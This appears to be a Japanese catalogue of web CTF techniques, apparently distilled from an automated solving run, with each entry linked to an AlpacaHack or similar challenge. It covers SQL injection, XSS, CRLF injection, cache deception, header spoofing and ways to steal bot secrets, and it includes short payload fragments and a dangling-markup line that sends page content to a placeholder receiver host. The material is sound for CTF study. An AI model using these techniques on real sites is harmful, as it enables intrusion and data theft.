長さ 38 の入力は先頭と末尾の 1 文字が検証されず、パスパラメータ経由で任意文字を挿入できる。

- 適用条件: Go google/uuid で Parse 後も元文字列をそのまま出力に使っている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 外部受信なしで XSS の結果をアプリ内のカウンタにビット単位で書き出す（成功） — [出典](alpacahack-daily/xwitter.md)

bot の cookie などを外部へ送れない場合、アプリに誰でも増やせて誰でも読めるカウンタ（Like 数など）があれば、それを書き出し先にする。秘密の各ビットに1つずつカウンタを割り当て、ビットが立っているときだけ1回増やす。bot の滞在時間が短いときは、値そのものを回数で表すより送信数が少なく済む。

- 適用条件: XSS が bot の文脈で動く。外部への送信が禁止または不可能。アプリに公開で読み書きできる状態（カウンタ、投稿など）がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Execution After Redirect によるボディ漏洩（成功） — [出典](alpacahack-daily/redirecting-to-login-page.md)

リダイレクト応答後も処理が続く実装では、302 のボディに秘匿情報が含まれる。リダイレクトを追従せず生レスポンスを確認する。

- 適用条件: サーバが Location ヘッダ送出後に exit/die せず出力を続ける
- 根拠: official verdict: correct (verified solve recorded in the source run)

### JSON パーサ差異による検証バイパス（成功） — [出典](alpacahack-daily/beat-the-alpaca-lord.md)

フロントの厳密キー検証と、バックエンド(Go)の大文字小文字無視・重複キー後勝ちのデコードの差で値を上書きする。

- 適用条件: 検証層が未知キーを許容しそのまま JSON を下流へ転送する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 未エスケープ '.' の IP 正規表現経由の SQLi（成功） — [出典](alpacahack-daily/ip-blocked-secret.md)

fullmatch の IP 検証で '.' が任意文字なので、ヘッダ値に引用符を混ぜて SQL を壊せる。末尾の ' と次フィールドの開き引用符で文字列を閉じ、後続フィールドを生 SQL 化する。

- 適用条件: ヘッダ値が文字列連結で SQL に入り、検証が緩い正規表現であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### RETURNING 付き INSERT で副問い合わせを別列へ保存し表示（成功） — [出典](alpacahack-daily/ip-blocked-secret.md)

INSERT の値に (select ...) を入れ、後で表示される列に秘密値を保存して読み出す。後段の照合条件(ip一致)も注入結果が検証を通るよう設計する。

- 適用条件: 保存値が後で画面に出ること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 検索フィルタ後除外によるブールオラクル（成功） — [出典](alpacahack-daily/alpaca-blog.md)

秘匿レコードを出力直前に除外しても、マッチの有無で応答構造が変わるなら部分一致検索で内容を 1 文字ずつ復元できる。

- 適用条件: 検索対象に秘匿データが含まれ、マッチ有無で応答に差が出る
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ログイン成否を oracle とした SQLite boolean blind SQLi（成功） — [出典](alpacahack-daily/secret-table-3.md)

AND (条件) -- を付加し、length と unicode(substr()) の二分探索で別テーブルの値を抽出する。

- 適用条件: 文字列連結の SQL に注入でき、結果の有無が応答差として観測できること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Redirect Location を oracle にした逐次復元（成功） — [出典](alpacahack-daily/lucky-redirect.md)

redirect を追従せず Location を読み、当たり/外れで分岐するルートを retry で辿る

- 適用条件: 秘密が URL ルートに埋め込まれ、確率的判定で redirect する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### proxy_cache_lock のない nginx キャッシュへの同時ミスで upstream の2回目以降の応答を得る（成功） — [出典](alpacahack-daily/cache-me-if-you-can-2.md)

nginx の proxy_cache は既定で proxy_cache_lock off のため、同じキーのキャッシュミスが同時に来るとすべて upstream に転送される。最初の応答だけが特別（ダミーなど）で後の応答が秘密を含む場合、キャッシュが空の状態で同じ URL を一斉に送れば、キャッシュされない側の応答から秘密を得られる。

- 適用条件: nginx などのリバースプロキシキャッシュの前段で、upstream の応答が回数で変わる。キャッシュがまだ空の状態を用意できる（インスタンスの再起動など）
- 根拠: official verdict: correct (verified solve recorded in the source run)

### image/ prefix MIME check bypass: image/svg+xml or comma-joined 'image/png, text/html'（成功） — [出典](alpacahack-daily/small-image-uploader-2.md)

アップロード時に mimetype が image/ で始まるかだけを見て、その値で配信するサーバーでは、image/svg+xml の SVG や 'image/png, text/html' を送ると同一 origin で script が動く。

- 適用条件: クライアント指定の Content-Type をそのまま保存・配信し、検査が接頭辞の比較だけ。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### CGI ヘッダ経由の CRLF injection で text/plain を text/html に変える（成功） — [出典](alpacahack-daily/greetings-cgi.md)

ヘッダ値に入る入力へ改行を混ぜ、Content-Type を上書きして空行以降に任意の本文を置く。

- 適用条件: 入力が CGI などのヘッダ出力に未検証で入り、改行がデコードされる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### X-Forwarded-For 偽装による IP 制限回避（成功） — [出典](alpacahack-daily/flag-for-localhost.md)

リバースプロキシが XFF に追記するだけで、アプリが trust proxy 全信頼のとき、最左要素を偽装して送信元 IP 判定を突破する。

- 適用条件: Express の trust proxy=true 等、XFF の最左値を信頼する構成。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### NUL バイトによる C 文字列キー切り詰め（成功） — [出典](alpacahack-daily/c-auth-cauth.md)

Python 側では有効な NUL 入りキーが C 製 JSON パーサでは切り詰められ、予約キーと衝突する。

- 適用条件: C 実装の JSON パーサを使い、先頭一致でキー検索する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 平文 HTTP/2 (h2c) へ prior knowledge で接続（成功） — [出典](alpacahack-daily/site2-site-2.md)

TLS なしの HTTP/2 サーバは Upgrade や ALPN が無く、curl --http2-prior-knowledge か手組みのフレームで接続する。

- 適用条件: サーバが node:http2 の createServer など h2c のみで待ち受けている。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### TLS サーバ証明書のカスタム拡張を読む（成功） — [出典](alpacahack-daily/alpaca-certification.md)

ハンドシェイクで提示される証明書を取得し、拡張フィールドや DER 内の文字列から埋め込み値を抽出する。

- 適用条件: 対象が TLS で自己署名または任意の証明書を提示し、ソースに証明書生成設定がある場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 拡張子ベースのキャッシュ規則を使った Web Cache Deception（成功） — [出典](alpacahack-daily/secret-renderer.md)

動的ページの URL 末尾に .css などを付けてキャッシュ対象にし、被害者(bot)に先にアクセスさせて秘密入りの応答を保存させ、攻撃者が同 URL を取得する。

- 適用条件: プロキシが拡張子だけでキャッシュを決め、キーに認証情報を含まない。バックエンドが余分な拡張子付きパスを受理する。被害者を誘導できる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### XSS から phpinfo を fetch して HttpOnly cookie を回収（成功） — [出典](alpacahack-daily/nano-services.md)

同一オリジンの phpinfo() 出力は HTTP_COOKIE を含むため、HttpOnly でも XSS から fetch して読める。

- 適用条件: 任意の引数なし関数を呼べる、または phpinfo/環境表示ページに到達できる。XSS が bot 上で動く
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 未制限の動的関数呼び出し (function_exists + $func())（成功） — [出典](alpacahack-daily/nano-services.md)

function_exists による許可は組み込み関数も通すため、ホワイトリストが必要。

- 適用条件: ユーザ入力が関数名として呼ばれる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Bot が攻撃者ページのフォームに入力する秘密を input イベントで窃取（成功） — [出典](alpacahack-daily/looks-like-alpacahack.md)

bot が自分のページの入力欄に秘密を type する設計では、ページ側 JS の input リスナーで値を外部へ beacon する。

- 適用条件: bot が任意 URL を開き、ページ条件(title など)を満たすと入力する。外部送信が可能。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### クエリ文字列でキャッシュキーを変えて upstream の初回応答だけ消費する（成功） — [出典](alpacahack-daily/cache-me-if-you-can.md)

プロキシキャッシュのキーがクエリ文字列を含む場合、別クエリで初回リクエストを消費させ、本来のURLを後からミスさせて2回目以降の応答を得る。

- 適用条件: upstream の応答が回数依存で、キャッシュキーに request_uri が含まれる（proxy_cache_key 未設定など）
- 根拠: official verdict: correct (verified solve recorded in the source run)

### CSS attribute selector exfiltration with var() layered backgrounds（成功） — [出典](alpacahack-daily/style-your-alpaca.md)

属性値を ^= $= *= セレクタで判定し、一致ごとに別 custom property に url() を入れて多重 background-image で一括フェッチさせる。

- 適用条件: CSS 注入可能、style-src unsafe-inline、img-src が外部許可、secret が属性に出る
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Reconstruct short secret from bigram set（成功） — [出典](alpacahack-daily/style-your-alpaca.md)

先頭/末尾/bigram の存在集合から候補を列挙し、完全一致セレクタで検証して確定する。

- 適用条件: secret が短く文字種が小さい
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Go json の大小無視キーとスライス再利用による応答フィールド偽装（成功） — [出典](alpacahack-daily-b-side-2026-11/mixtaskytterx-mixtaskytter𝕏.md)
<!-- munin:2cc73c8da6ee71f0 -->

GraphQL クエリを文字列連結で作る Go のプロキシでは、エイリアスで大文字小文字だけ違うキー（userTweeyos/usertweeyos）を追加し、二つ目の配列で既存要素の一部フィールドだけを上書きできる。アクセス制御がデコード後の値に依存していれば回避できる。

- 適用条件: クエリ注入が可能で、プロキシが encoding/json で既存の構造体スライスにデコードし、そのフィールドで認可判定していること。注入位置が二段目なら保存データ経由の二次インジェクションを使う。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### DOM clobbering と bfcache 復元による二段階の XSS（成功） — [出典](alpacahack-daily-b-side-2026-11/spinnin.md)
<!-- munin:dab90413c1a8ef23 -->

消毒済み HTML の中の textarea id がページ本来の入力欄より先に getElementById で見つかると、その value（実体参照が解けた文字列）が再度 innerHTML に入る。pageshow で描画するページなら、別ウィンドウで遷移させて history.back() で bfcache から戻し、二度目の描画を起こせる。

- 適用条件: 消毒後の HTML を innerHTML に入れ、同じ id の要素を後で読み直す処理があること。読み直しが pageshow などで再発火できること。DOMPurify の SANITIZE_DOM が止めない id（input など）であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 名前ベースの仮想ホストに Host ヘッダを偽って接続する（成功） — [出典](alpacahack-daily-2026-02/magic-engine.md)
<!-- munin:6f5fd95b629d07e6 -->

server_name で振り分ける設定では、Host を合わせるだけで別のサイトの中身が返る。

- 適用条件: nginx 設定に既定以外の server_name がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Flask のデバッグモードで例外を起こしてソースの秘密を読む（成功） — [出典](alpacahack-daily-2026-02/plz-login.md)
<!-- munin:e149693238f3d28c -->

debug=True の 500 ページはトレースバックに周辺のソース行を表示し、ハードコードされた秘密が見える。

- 適用条件: app.run(debug=True) で、入力から例外を起こせる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### URL 解析がタブや改行を取り除くことを使って javascript: の禁止を回避する（成功） — [出典](alpacahack-daily-2026-02/you-are-being-redirected.md)
<!-- munin:abffb5202c2a510d -->

WHATWG URL はタブと改行を除去する。文字列で禁止語を検査してから URL に渡すと、java%09script: が javascript: になる。

- 適用条件: 遷移先の禁止語を includes で検査し、その後 new URL で解析する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### PHP のストリームラッパーでパスの先頭文字の検査を回避する（成功） — [出典](alpacahack-daily-2026-02/alpaca-rangers.md)
<!-- munin:e4950dfa0775095e -->

file:///flag.txt や php://filter は / で始まらず .. も含まないので、単純な文字列検査を通る。

- 適用条件: file_get_contents にユーザー入力を渡し、先頭の / と .. だけを禁止している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### サーバーに状態のない署名付き Cookie を再送して進行を巻き戻す（成功） — [出典](alpacahack-daily-2026-02/rock-paper-scissors-lizard-spock.md)
<!-- munin:b463a3c19de1a748 -->

署名は改ざんを防ぐが、古い正当な値の再送は防がない。進行状態を Cookie だけに持つと巻き戻せる。

- 適用条件: 連勝数などの進行状態が署名付き Cookie にあり、サーバー側の記録がない
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 入れ子の __toString と警告メッセージでファイル内容を漏らす（成功） — [出典](alpacahack-b-side/resume-maker.md)
<!-- munin:4793305348cdeecf -->

オブジェクトを別のオブジェクトのプロパティに入れると、__toString が連鎖して呼ばれる。内側で読んだ内容が外側のファイル名になれば、失敗時の警告に内容が出る。

- 適用条件: unserialize に任意の値を渡せ、__toString でファイルを読むクラスがあり、display_errors が有効
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 無害化の後の切り詰めで属性を閉じさせない（成功） — [出典](alpacahack-b-side/todo-list.md)
<!-- munin:1df5efb8d0656a77 -->

サニタイズ後に長さで切ると、閉じていない属性やタグが残る。隣接する別の出力の文字列が属性値の続きとして解釈され、イベントハンドラを注入できる。

- 適用条件: サニタイズ後に slice などで切り詰め、複数の出力が同じページに並ぶ
- 根拠: official verdict: correct (verified solve recorded in the source run)

### path 付き Cookie で bot のリクエストを自分のセッションに向ける（成功） — [出典](alpacahack-b-side/todo-list.md)
<!-- munin:ac901709c275f943 -->

より長い path の Cookie は同名の Cookie より先に送られる。httpOnly の Cookie があっても、path=/todos の Cookie を JS で設定すれば bot の POST を自分のセッションに記録させられる。

- 適用条件: bot の閲覧ページで JS が動き、書き込み先がセッション Cookie で決まる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### インライン sourceMappingURL から元ソースを復元する（成功） — [出典](mod-u25-2026/6-圧縮されただけの秘密.md)
<!-- munin:70c227ab365a263a -->

minify 済み JS の末尾にある data URI 形式の sourceMappingURL を base64 デコードし、sourcesContent から minify 前のソースとコメントを取り出す。

- 適用条件: 配布またはサーバ上の JS に sourceMappingURL が残っている場合。外部 .map だけでなくインライン埋め込みも確認する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 「テスト用」と明記された HTML コメントの flag を囮として扱う（成功） — [出典](mod-u25-2026/6-圧縮されただけの秘密.md)
<!-- munin:3718c5d934eca087 -->

HTML コメント内の flag 形式文字列が test や do-not-use を名乗る場合は提出せず、より深い層（ソースマップ等）を探す。

- 適用条件: 簡単に見つかる位置に flag 形式の文字列があり、文言が正規の値でないことを示唆するとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### パズル取得 API の応答に含まれる正解データを描画する（成功） — [出典](mod-u25-2026/8-終の景を識る.md)
<!-- munin:654a3b05492ba6fc -->

フロントエンドが呼ぶ API の JSON を直接取得し、表示に使わないフィールド（正解ビットマップ等）がないか確認する。あれば盤面サイズに整形して描画する。

- 適用条件: 答え合わせをクライアント側で行うゲーム・パズル系の Web アプリ。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 部分文字列ブロックリストを文字列エスケープと str.format の属性参照で回避する（成功） — [出典](mod-u25-2026/28-蜃楼海市.md)
<!-- munin:c3bb50ab4ba89232 -->

生の入力文字列だけを検査する評価器に対し、禁止文字列を \x エスケープで書いて評価後に復元させ、format の {0.attr} 記法で関数の __globals__ などを文字列化して読む。

- 適用条件: Python 式・テンプレートを評価する機能が、AST 評価前のソース文字列に対するブロックリストで守られているとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 一致長を返す検証応答を 1 文字ずつのオラクルとして使う（成功） — [出典](mod-u25-2026/28-蜃楼海市.md)
<!-- munin:44d295b072917691 -->

秘密値の照合結果として一致した先頭文字数が返る場合、文字種ごとに候補を送り、一致長が増えた文字を確定させて先頭から秘密を復元する。

- 適用条件: 照合 API がエラー時に詳細な一致情報を返し、試行回数に実効的な制限がないとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 署名鍵が公開ディレクトリに置かれていないか確かめる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/stateless-auth.md)
<!-- munin:b0c05846fabcd715 -->

JWT の秘密鍵をファイルに保存するアプリは、保存先が静的ファイルの公開ディレクトリになっていることがある。鍵が取れれば任意の主体のトークンを作れる。

- 適用条件: 鍵をファイルに書き出す処理があり、その場所が static などの公開パスの下にある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### JavaScript の replace(文字列) は最初の 1 個しか置き換えない（成功） — [出典](alpacahack-daily-未解答-2026-12-01/babybypass.md)
<!-- munin:350d63f60eeeadfa -->

String.prototype.replace に文字列を渡すと最初の一致だけが置き換わる。引用符の除去をこれで行っていると、引用符を 2 つ送れば 1 つ残り、SQL インジェクションになる。

- 適用条件: 入力の無害化に replace("'", "") のような文字列置換を使い、結果を SQL 文字列に連結している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 空白で分割される入力の XSS は / と引用符で属性を区切る（成功） — [出典](alpacahack-daily-未解答-2026-12-01/list-sharing.md)
<!-- munin:d6d94b0fe11e0f5f -->

入力が空白で分割される innerHTML 注入では、<img/src="x"onerror=...> のように / と引用符の直後で属性を続け、+ の代わりにテンプレートリテラルを使えば空白なしで XSS が書ける。

- 適用条件: 入力を \s+ で分割して各要素を innerHTML に入れている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 注入の後ろに固定文字列が付くときは // で JS の注釈にする（成功） — [出典](alpacahack-daily-未解答-2026-12-01/animal-viewer.md)
<!-- munin:977f73da947fde51 -->

イベントハンドラに注入した JS の直後にページ側の固定文字列（.png など）が続くと、式の一部として評価されて結果が壊れる。末尾を // にすれば残りは注釈になる。

- 適用条件: 属性値の途中に入力が入り、その後ろに固定の拡張子や文字列が連結される
- 根拠: official verdict: correct (verified solve recorded in the source run)

### nonce が関数の呼び忘れで固定になっていないか確かめる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/hello-programmer.md)
<!-- munin:b939c1ca03c9c1c6 -->

nonce の生成で token_bytes などを呼ばずに関数オブジェクトを文字列化すると、値はプロセスごとに一定になる。応答の CSP ヘッダから読み取り、同じ nonce の script を注入できる。

- 適用条件: CSP が nonce 方式で、複数回の応答で nonce が変わらない
- 根拠: official verdict: correct (verified solve recorded in the source run)

### script が使えないときは閉じない属性で後続の本文を漏らす（成功） — [出典](alpacahack-daily-未解答-2026-12-01/no-js.md)
<!-- munin:36e06af6a27ed45e -->

script-src が禁止でも、画像の読み込みが許されていれば <img src="https://受信先/? のように属性を閉じずに注入し、次の引用符までの本文を URL として送らせられる（dangling markup）。改行と < を両方含むと Chrome が遮断する点に注意する。

- 適用条件: HTML 注入があり、秘密が注入箇所より後ろに描画され、img などの外部読み込みが許されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### すぐ消される貼り付けは paste イベントで捕まえる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/slipboard.md)
<!-- munin:90fd26b7142d3563 -->

bot が秘密を貼り付けてすぐ消す場合でも、事前に注入したスクリプトの paste イベントで clipboardData を読めば取得できる。input イベントでの取得を予備にする。

- 適用条件: XSS があり、bot が秘密を入力欄へ貼り付ける操作をする
- 根拠: official verdict: correct (verified solve recorded in the source run)

### fetch の URL に入る ID で ../ を使い別の API の応答を取り込ませる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/small-image-uploader.md)
<!-- munin:49f7df2bf119443c -->

クライアント側で fetch(`/api/x/${id}`) の結果を innerHTML に入れている場合、id に ../ を含めると別の API（アップロード内容をそのまま返すものなど）の応答を取り込ませられる。

- 適用条件: クエリの ID が検査なしで fetch の URL に入り、応答が innerHTML に入る
- 根拠: official verdict: correct (verified solve recorded in the source run)
